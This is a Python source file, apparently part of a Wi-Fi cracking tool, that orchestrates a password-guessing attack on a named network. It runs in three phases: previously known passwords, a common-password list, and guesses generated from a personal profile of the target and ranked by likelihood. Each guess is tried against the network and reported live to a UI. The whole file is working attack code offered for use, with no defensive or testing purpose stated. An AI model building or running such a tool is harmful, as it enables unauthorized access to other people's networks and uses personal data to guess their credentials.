"""
attacker.py — Attack session orchestrator.

Runs 3 phases in order:
  Phase 1 – Previous passwords (user-supplied, tried first — highest confidence)
  Phase 2 – Common passwords   (pre-loaded list from engine.py)
  Phase 3 – Personal prediction (generated from PersonProfile, sorted by score)

Each phase streams live events back to the caller via `emit_fn`.
The attack can be stopped at any time via stop().
"""
from __future__ import annotations

import threading
import time
from typing import Callable, List, Optional

from engine import COMMON_PASSWORDS
from generator import generate
from profile import PersonProfile
from wifi_scanner import try_password

# ── Event types emitted to the UI ────────────────────────────────────────────
EV_LOG      = "log"         # general status message
EV_TRYING   = "trying"      # currently testing this password
EV_PROGRESS = "progress"    # { tried, total, phase, pct, speed }
EV_PHASE    = "phase"       # phase changed
EV_FOUND    = "found"       # password found!
EV_DONE     = "done"        # attack finished without success
EV_ERROR    = "error"       # something went wrong

# ── Phase names ───────────────────────────────────────────────────────────────
PHASE_PREV   = "Previous Passwords"
PHASE_COMMON = "Common Passwords"
PHASE_PRED   = "Personal Prediction"


class AttackSession:
    def __init__(
        self,
        ssid:               str,
        previous_passwords: List[str] | None = None,
        profile:            Optional[PersonProfile] = None,
        min_len:            int = 4,
        max_len:            int = 24,
        connect_timeout:    int = 12,
    ):
        self.ssid             = ssid
        self.previous         = [p.strip() for p in (previous_passwords or []) if p.strip()]
        self.profile          = profile
        self.min_len          = min_len
        self.max_len          = max_len
        self.connect_timeout  = connect_timeout

        self._stop_event      = threading.Event()
        self._thread: Optional[threading.Thread] = None
        self.found_password: Optional[str] = None

    # ── Control ───────────────────────────────────────────────────────────────

    def start(self, emit_fn: Callable[[str, dict], None]) -> None:
        """Start the attack in a background thread."""
        self._stop_event.clear()
        self._thread = threading.Thread(
            target=self._run, args=(emit_fn,), daemon=True
        )
        self._thread.start()

    def stop(self) -> None:
        """Signal the attack to stop gracefully."""
        self._stop_event.set()

    def is_alive(self) -> bool:
        return self._thread is not None and self._thread.is_alive()

    # ── Main attack loop ──────────────────────────────────────────────────────

    def _run(self, emit: Callable[[str, dict], None]) -> None:
        try:
            self._do_run(emit)
        except Exception as e:
            emit(EV_ERROR, {"message": str(e)})

    def _do_run(self, emit: Callable[[str, dict], None]) -> None:
        # Build the full ordered list of passwords to try
        emit(EV_LOG, {"text": "Building password list…", "level": "info"})

        phase1_list = _dedup(self.previous)
        phase2_list = _dedup(
            [p for p in COMMON_PASSWORDS
             if self.min_len <= len(p.strip()) <= self.max_len],
            exclude=set(phase1_list),
        )

        if self.profile:
            emit(EV_LOG, {"text": "Generating personal predictions…", "level": "info"})
            cands, contrib = generate(self.profile)
            phase3_sorted = sorted(
                [pw for pw, score in cands.items()
                 if self.min_len <= len(pw) <= self.max_len],
                key=lambda pw: -cands[pw],
            )
            exclude = set(phase1_list) | set(phase2_list)
            phase3_list = [pw for pw in phase3_sorted if pw not in exclude]
            emit(EV_LOG, {
                "text": f"Personal prediction: {len(phase3_list):,} candidates",
                "level": "info",
            })
        else:
            phase3_list = []

        total = len(phase1_list) + len(phase2_list) + len(phase3_list)
        emit(EV_LOG, {
            "text": (
                f"Total: {total:,} passwords to try  "
                f"(prev={len(phase1_list)}, common={len(phase2_list)}, "
                f"predicted={len(phase3_list):,})"
            ),
            "level": "info",
        })

        tried    = 0
        t_start  = time.time()

        # ── Phase helper ──────────────────────────────────────────────────────
        def run_phase(phase_name: str, wordlist: List[str]) -> bool:
            nonlocal tried
            if not wordlist:
                return False

            emit(EV_PHASE, {
                "name":  phase_name,
                "count": len(wordlist),
                "tried": tried,
                "total": total,
            })
            emit(EV_LOG, {
                "text":  f"▶  Starting phase: {phase_name}  ({len(wordlist):,} passwords)",
                "level": "phase",
            })

            for pw in wordlist:
                if self._stop_event.is_set():
                    emit(EV_LOG, {"text": "Attack stopped by user.", "level": "warn"})
                    return False

                emit(EV_TRYING, {"password": pw, "tried": tried, "total": total})

                elapsed  = time.time() - t_start
                speed    = round(tried / elapsed, 2) if elapsed > 0 else 0
                pct      = round(tried / total * 100, 1) if total else 0

                emit(EV_PROGRESS, {
                    "tried": tried,
                    "total": total,
                    "phase": phase_name,
                    "pct":   pct,
                    "speed": speed,
                })

                success = try_password(self.ssid, pw, self.connect_timeout)
                tried += 1

                if success:
                    self.found_password = pw
                    emit(EV_FOUND, {
                        "password": pw,
                        "tried":    tried,
                        "phase":    phase_name,
                        "elapsed":  round(time.time() - t_start, 1),
                    })
                    return True

                emit(EV_LOG, {"text": f"✗  {pw}", "level": "fail"})

            return False

        # ── Run all phases ────────────────────────────────────────────────────
        if run_phase(PHASE_PREV,   phase1_list): return
        if run_phase(PHASE_COMMON, phase2_list): return
        if run_phase(PHASE_PRED,   phase3_list): return

        elapsed = round(time.time() - t_start, 1)
        emit(EV_DONE, {
            "tried":   tried,
            "total":   total,
            "elapsed": elapsed,
        })
        emit(EV_LOG, {
            "text":  f"Attack finished. {tried:,} passwords tried in {elapsed}s. No match found.",
            "level": "warn",
        })


# ── Helpers ───────────────────────────────────────────────────────────────────

def _dedup(lst: List[str], exclude: set[str] | None = None) -> List[str]:
    seen:  set[str] = set(exclude or [])
    out:   List[str] = []
    for item in lst:
        if item and item not in seen:
            seen.add(item)
            out.append(item)
    return out
